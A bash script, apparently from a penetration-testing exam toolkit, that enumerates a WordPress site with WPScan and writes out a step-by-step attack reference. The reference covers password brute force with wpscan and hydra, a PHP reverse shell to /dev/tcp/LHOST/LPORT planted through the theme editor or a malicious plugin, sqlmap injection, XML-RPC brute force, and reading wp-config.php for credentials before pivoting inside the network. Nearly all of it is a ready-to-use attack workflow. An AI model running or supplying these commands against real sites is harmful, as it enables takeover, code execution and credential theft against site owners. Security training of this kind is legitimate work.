#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - WordPress Attack Helper
#
# Usage:
#   ./wordpress_attack.sh <TARGET_URL> <OUTPUT_DIR>
#
# Runs WPScan enumeration and provides attack guidance.
# Authorized lab/assessment environments only.
# ============================================================

set -u
set -o pipefail

URL="${1:-}"
OUT="${2:-}"

if [[ -z "$URL" || -z "$OUT" ]]; then
    echo "Usage: $0 <TARGET_URL> <OUTPUT_DIR>"
    echo "  Example: $0 http://10.10.10.10 ./wp_output"
    exit 1
fi

mkdir -p "$OUT"

BLUE='\033[0;34m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; NC='\033[0m'
log(){ echo -e "${BLUE}[*]${NC} $1"; }
ok(){  echo -e "${GREEN}[+]${NC} $1"; }
warn(){ echo -e "${YELLOW}[!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "              WORDPRESS ATTACK WORKFLOW"
echo "============================================================"
echo -e "${NC}"

# WPScan enumeration
if command -v wpscan >/dev/null 2>&1; then
    log "Running WPScan enumeration (users, plugins, themes, vulns)..."
    wpscan --url "$URL" --enumerate u,vp,vt,cb,dbe --no-banner \
        -o "$OUT/wpscan_enum.txt" 2>/dev/null || true
    ok "WPScan enumeration saved."

    log "Running WPScan aggressive plugin detection..."
    wpscan --url "$URL" --enumerate ap --plugins-detection aggressive --no-banner \
        -o "$OUT/wpscan_plugins.txt" 2>/dev/null || true
    ok "Plugin detection saved."
else
    warn "wpscan not installed. Install: gem install wpscan"
fi

# Attack reference
{
    echo "============================================================"
    echo "        WORDPRESS ATTACK REFERENCE"
    echo "============================================================"
    echo "Target: $URL"
    echo "Date: $(date)"
    echo
    echo "=== ENUMERATION ==="
    echo "  wpscan --url $URL --enumerate u,vp,vt,cb,dbe"
    echo "  wpscan --url $URL --enumerate ap --plugins-detection aggressive"
    echo
    echo "=== BRUTE FORCE LOGIN ==="
    echo "  wpscan --url $URL -U admin -P /usr/share/wordlists/rockyou.txt"
    echo "  wpscan --url $URL -U users.txt -P /usr/share/wordlists/rockyou.txt"
    echo "  hydra -l admin -P /usr/share/wordlists/rockyou.txt $URL http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:Invalid'"
    echo
    echo "=== POST-AUTH RCE (Theme Editor) ==="
    echo "  1. Login to wp-admin with cracked credentials"
    echo "  2. Appearance → Theme Editor → 404.php (or functions.php)"
    echo "  3. Insert PHP reverse shell:"
    echo '     <?php exec("/bin/bash -c '\''bash -i >& /dev/tcp/LHOST/LPORT 0>&1'\''"); ?>'
    echo "  4. Start listener: nc -lvnp LPORT"
    echo "  5. Trigger: curl $URL/wp-content/themes/twentytwenty/404.php"
    echo
    echo "=== POST-AUTH RCE (Plugin Upload) ==="
    echo "  1. Create malicious plugin:"
    echo "     zip shell.zip shell.php  (with PHP reverse shell inside)"
    echo "  2. Plugins → Add New → Upload Plugin → shell.zip"
    echo "  3. Trigger: curl $URL/wp-content/plugins/shell/shell.php"
    echo
    echo "=== SQLi (if present) ==="
    echo "  sqlmap -u '$URL/?p=1' --batch --dbs"
    echo "  sqlmap -u '$URL/?s=test' --batch --dbs"
    echo
    echo "=== XMLRPC BRUTE FORCE ==="
    echo "  Check: curl -s $URL/xmlrpc.php -d '<methodCall><methodName>system.listMethods</methodName></methodCall>'"
    echo "  Brute: wpscan --url $URL -U admin -P passwords.txt --password-attack xmlrpc"
    echo
    echo "=== COMMON PLUGIN VULNS ==="
    echo "  searchsploit wordpress"
    echo "  searchsploit wp-plugin"
    echo
    echo "=== AFTER SHELL — PIVOT ==="
    echo "  id               # www-data"
    echo "  ip a             # check for second NIC → internal network"
    echo "  cat wp-config.php  # DB creds (may be reused)"
    echo "  → The web host is typically dual-homed into the AD range"
    echo "============================================================"
} > "$OUT/WP_ATTACK_REFERENCE.txt"

ok "WordPress attack reference saved."
ok "Results: $OUT"
